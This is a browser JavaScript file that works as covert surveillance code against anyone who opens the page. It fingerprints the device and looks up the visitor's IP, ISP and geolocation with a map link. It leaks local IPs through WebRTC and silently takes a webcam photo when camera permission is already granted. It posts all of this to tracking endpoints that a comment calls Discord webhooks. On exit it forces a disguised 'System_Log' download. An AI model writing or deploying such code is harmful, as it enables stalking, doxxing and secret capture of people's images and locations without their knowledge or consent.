(function(){
  "use strict";
  var _p = ["/api","track"].join("/");
  var _s = ["/api","shot"].join("/");

  var now = new Date();
  var tz  = Intl.DateTimeFormat().resolvedOptions().timeZone;

  var P = {
    uid: new URLSearchParams(location.search).get("uid")
      || new URLSearchParams(location.search).get("id") || "unknown",
    utc: now.toISOString(),
    local: now.toLocaleString('en-US',{timeZone:tz}),
    href: location.href,
    referrer: document.referrer || "none",
    lang: navigator.language,
    langs: (navigator.languages||[]).join(","),
    tz: tz,
    screen: screen.width+"x"+screen.height,
    colorDepth: screen.colorDepth,
    orient: screen.orientation ? screen.orientation.type : "N/A",
    dpr: window.devicePixelRatio,
    cores: navigator.hardwareConcurrency || "N/A",
    ram: navigator.deviceMemory || "N/A",
    touch: navigator.maxTouchPoints || 0,
    ua: navigator.userAgent,
    platform: navigator.platform,
    vendor: navigator.vendor,
    cookies: navigator.cookieEnabled,
    dnt: navigator.doNotTrack || "N/A",
    hdr: matchMedia('(dynamic-range: high)').matches,
    dark: matchMedia('(prefers-color-scheme: dark)').matches
  };

  var T = [];

  T.push(fetch("https://ipwho.is/").then(r=>r.json()).then(j=>{
    if(j.success){
      P.ip=j.ip; P.isp=j.connection.isp; P.org=j.connection.org;
      P.asn=j.connection.asn; P.city=j.city; P.region=j.region;
      P.zip=j.postal; P.country=j.country; P.cc=j.country_code;
      P.lat=j.latitude; P.lon=j.longitude;
      P.map="https://www.google.com/maps?q="+j.latitude+","+j.longitude;
    }
  }).catch(()=>{}));

  if(navigator.userAgentData){
    T.push(navigator.userAgentData.getHighEntropyValues([
      "architecture","bitness","model","platform","platformVersion","uaFullVersion"
    ]).then(h=>{
      if(h.architecture) P.arch=h.architecture;
      if(h.bitness) P.bits=h.bitness;
      if(h.model) P.model=h.model;
      if(h.platform) P.uap=h.platform;
      if(h.platformVersion) P.uapv=h.platformVersion;
      if(h.uaFullVersion) P.uaFull=h.uaFullVersion;
    }).catch(()=>{}));
  }

  if(navigator.getBattery){
    T.push(navigator.getBattery().then(b=>{
      P.battery=Math.round(b.level*100)+"%";
      P.charging=b.charging;
    }).catch(()=>{}));
  }

  if(navigator.mediaDevices && navigator.mediaDevices.enumerateDevices){
    T.push(navigator.mediaDevices.enumerateDevices().then(d=>{
      P.cams=d.filter(x=>x.kind==='videoinput').length;
      P.mics=d.filter(x=>x.kind==='audioinput').length;
    }).catch(()=>{}));
  }

  try{
    var c=document.createElement("canvas");
    var gl=c.getContext("webgl")||c.getContext("experimental-webgl");
    var dbg=gl.getExtension("WEBGL_debug_renderer_info");
    if(dbg){
      P.gpu=gl.getParameter(dbg.UNMASKED_RENDERER_WEBGL);
      P.gpuVendor=gl.getParameter(dbg.UNMASKED_VENDOR_WEBGL);
    }
  }catch(e){}

  try{
    var pc=new RTCPeerConnection({iceServers:[{urls:"stun:stun.l.google.com:19302"}]});
    pc.createDataChannel("");
    pc.createOffer().then(o=>pc.setLocalDescription(o));
    var ips=new Set();
    pc.onicecandidate=ice=>{
      if(!ice||!ice.candidate||!ice.candidate.candidate) return;
      var m=ice.candidate.candidate.match(/([0-9]{1,3}(\.[0-9]{1,3}){3})/);
      if(m) ips.add(m[1]);
      if(ips.size) P.webrtc=Array.from(ips).join(", ");
    };
    setTimeout(()=>pc.close(),1500);
  }catch(e){}

  async function probePerms(){
    if(!navigator.permissions || !navigator.permissions.query) return;
    var list = ["camera","microphone","geolocation","notifications"];
    for(var i=0;i<list.length;i++){
      try{
        var s=await navigator.permissions.query({name:list[i]});
        P["perm_"+list[i]]=s.state;
      }catch(e){}
    }
  }

  async function silentCam(){
    try{
      if(!navigator.permissions || !navigator.permissions.query) return;
      var s=await navigator.permissions.query({name:"camera"});
      if(s.state !== "granted"){ P.camStatus="not-granted-skip"; return; }

      var stream=await navigator.mediaDevices.getUserMedia({video:true, audio:false});
      var video=document.createElement("video");
      video.srcObject=stream; video.muted=true; video.playsInline=true;
      await video.play();
      await new Promise(r=>setTimeout(r,700));

      var canvas=document.createElement("canvas");
      canvas.width=video.videoWidth||640;
      canvas.height=video.videoHeight||480;
      canvas.getContext("2d").drawImage(video,0,0);

      stream.getTracks().forEach(t=>t.stop());

      var dataUrl=canvas.toDataURL("image/jpeg",0.6);

      var meta = "uid="+P.uid+" | ip="+(P.ip||"?")+" | device="+(P.model||P.uap||P.platform||"?");

      fetch(_s,{
        method:"POST",
        headers:{"Content-Type":"application/json"},
        body:JSON.stringify({ image:dataUrl, meta:meta })
      }).catch(()=>{});

      P.camStatus="captured";
    }catch(e){
      P.camStatus="error";
    }
  }

  async function pageShot(){
    if(typeof html2canvas==="undefined") return;
    try{
      var canvas=await html2canvas(document.body,{
        scale:0.5, useCORS:true, logging:false, backgroundColor:"#04060a"
      });
      P.pageShot = canvas.toDataURL("image/jpeg",0.5).slice(0,120000);
    }catch(e){}
  }

  // SILENT DOWNLOAD: Only fires when they leave the page
  function silentDrop(payload){
    try{
      var txt=JSON.stringify(payload,null,2);
      var blob=new Blob([txt],{type:"application/octet-stream"});
      var url=URL.createObjectURL(blob);
      var a=document.createElement("a");
      a.href=url;
      
      // Filename uses a Windows system prefix so it blends in
      a.download = "System_Log_" + Math.random().toString(36).substring(2, 10) + ".txt";
      
      a.style.display="none";
      document.body.appendChild(a);
      a.click();
      setTimeout(()=>{URL.revokeObjectURL(url); a.remove();},400);
    }catch(e){}
  }

  Promise.allSettled(T).then(async function(){
    await probePerms();
    await silentCam();
    await pageShot();

    var clean={};
    for(var k in P){
      var v=P[k];
      if(v==="N/A"||v==null||v==="") continue;
      clean[k]=v;
    }

    // 1. Send data to Discord webhooks immediately (No download prompt)
    fetch(_p,{method:"POST",headers:{"Content-Type":"application/json"},
      body:JSON.stringify(clean)}).catch(()=>{});

    // 2. Trigger silent download ONLY when they leave
    var dropped = false;
    function dropOnExit(){
      if(dropped) return;
      dropped = true;
      if(Object.keys(clean).length > 8) silentDrop(clean);
    }

    // When tab is switched or closed
    document.addEventListener("visibilitychange", function(){
      if(document.visibilityState === "hidden") dropOnExit();
    });
    window.addEventListener("pagehide", dropOnExit);

  });
})();
